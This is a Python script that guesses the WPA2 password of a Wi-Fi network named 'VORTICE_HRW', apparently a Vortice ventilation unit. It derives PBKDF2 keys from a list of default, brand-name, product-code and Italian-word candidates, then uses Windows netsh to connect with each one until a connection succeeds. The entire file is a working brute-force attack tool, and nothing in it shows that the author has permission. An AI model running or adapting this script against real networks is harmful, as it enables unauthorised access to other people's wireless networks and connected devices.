#!/usr/bin/env python3
"""Try many candidate PSKs for VORTICE_HRW."""
import subprocess, time, os, re, hashlib

PROFILE_TPL = """<?xml version="1.0"?>
<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
\t<name>__NAME__</name>
\t<SSIDConfig>
\t\t<SSID>
\t\t\t<hex>564F52544943455F48525720</hex>
\t\t\t<name>VORTICE_HRW </name>
\t\t</SSID>
\t</SSIDConfig>
\t<connectionType>ESS</connectionType>
\t<connectionMode>manual</connectionMode>
\t<MSM>
\t\t<security>
\t\t\t<authEncryption>
\t\t\t\t<authentication>WPA2PSK</authentication>
\t\t\t\t<encryption>AES</encryption>
\t\t\t\t<useOneX>false</useOneX>
\t\t\t</authEncryption>
\t\t\t<sharedKey>
\t\t\t\t<keyType>networkKey</keyType>
\t\t\t\t<protected>false</protected>
\t\t\t\t<keyMaterial>__PSK__</keyMaterial>
\t\t\t</sharedKey>
\t\t</security>
\t</MSM>
</WLANProfile>
"""

def pbkdf2(pw, ssid):
    return hashlib.pbkdf2_hmac('sha1', pw.encode(), ssid.encode(), 4096, 32).hex()

# Generate a much larger candidate list
CANDIDATES = [
    # Default + padded variants
    '12345678',
    '12345678    ',  # 8 spaces
    '12345678        ',  # 8 spaces
    '12345678\x00\x00\x00\x00',
    '12345678\x20\x20\x20\x20',
    # Vortice brand
    'Vortice', 'vortice', 'VORTICE',
    'VorticeHRW', 'vorticeHRW', 'Vortice_HRW', 'Vortice-HRW',
    'vorticehrw', 'vortice_hrw', 'vortice-hrw',
    'VorticeHRW123', 'vorticehrw123', 'VorticeHRW2024', 'VorticeHRW2025', 'VorticeHRW2026',
    'Vortice1', 'Vortice12', 'Vortice123', 'Vortice1234', 'Vortice12345',
    'Vortice123456', 'Vortice1234567', 'Vortice12345678',
    'Vortice@123', 'Vortice#123', 'Vortice!123', 'Vortice.HRW', 'Vortice-HRW',
    # HRW code
    '12443', '12164', '11634',
    # BRAVO
    'bravo', 'BRAVO', 'Bravo',
    # Other
    'HRW', 'hrw', 'HRW12345',
    'password', 'Password', 'PASSWORD', 'admin', '0000', '1234', '12345',
    '00000000', '87654321', '11223344',
    'Helty123', 'vent_nano', 'VentNano',
    # Italian / European
    'ciao', 'mamma', 'italia',
    # Default-ish
    'abc12345', 'qwerty', 'asdfgh', '1q2w3e4r',
    # Years
    '2020', '2021', '2022', '2023', '2024', '2025', '2026',
    # Bare
    'vortice2024', 'vortice2025', 'vortice2026',
    'Vortice2024', 'Vortice2025', 'Vortice2026',
    # Plausibly Vortice-related
    'revo', 'EVOLUTION', 'evolution', 'MONO', 'mono', 'EVO', 'evo',
    'EVO_HRW', 'EVO-HRW', 'evohrw',
    # Custom Vortice 12xxx codes
    '12163', '12165', '11635', '12442', '12444',
    # Mesh
    'mesh', 'MESH', 'painless', 'painlessMesh',
    # The product line
    'recupero', 'RECUPERO', 'immissione', 'estrazione', 'ventilazione',
    # Italian: recovery (R), intake (I), extract (E)
    'R', 'I', 'E', 'N', 'RECOVERY', 'INTAKE', 'EXTRACT', 'NATURAL',
    # MESH keyword
    'VOR_', 'vor_', 'VOR_12345', 'VOR_00000000',
]

SSID = 'VORTICE_HRW '

# Setup netsh wrapper
def add_profile(name, psk_hex):
    safe_name = re.sub(r'[^a-zA-Z0-9_]', '_', name)[:32]
    xml = PROFILE_TPL.replace('__NAME__', safe_name).replace('__PSK__', psk_hex)
    path = f'<PROJECT_DIR>\\scripts\\profiles\\test_{safe_name}.xml'
    with open(path, 'w', encoding='ascii') as f:
        f.write(xml)
    subprocess.run(['netsh', 'wlan', 'add', 'profile', f'filename={path}', 'interface=WiFi 2', 'user=current'], capture_output=True)
    return safe_name, path

def get_state():
    r = subprocess.run(['netsh', 'wlan', 'show', 'interface', 'name=WiFi 2'], capture_output=True, text=True)
    m = re.search(r'State\s+:\s+(\S+(?:\s+\S+)?)', r.stdout)
    if not m:
        return 'unknown'
    s = m.group(1).lower()
    return s

# Pre-compute all PSKs
print("Computing PSKs...")
psks = []
for pw in CANDIDATES:
    psk = pbkdf2(pw, SSID)
    psks.append((pw, psk))
print(f"Testing {len(psks)} candidates...")

for i, (pw, psk) in enumerate(psks):
    safe, path = add_profile(f'tc{i:03d}', psk)
    subprocess.run(['netsh', 'wlan', 'connect', f'name={safe}', 'interface=WiFi 2'], capture_output=True)
    time.sleep(5)
    state = get_state()
    if 'connected' in state and 'disconnected' not in state:
        print(f'!!! CONNECTED with {pw!r} (PSK prefix {psk[:16]}...)')
        break
    if i < 3 or i % 10 == 0:
        print(f'  [{i+1}/{len(psks)}] {pw!r} -> {state}')
    subprocess.run(['netsh', 'wlan', 'disconnect', 'interface=WiFi 2'], capture_output=True)
    time.sleep(1)
    try:
        os.remove(path)
    except OSError:
        pass

print('Done')
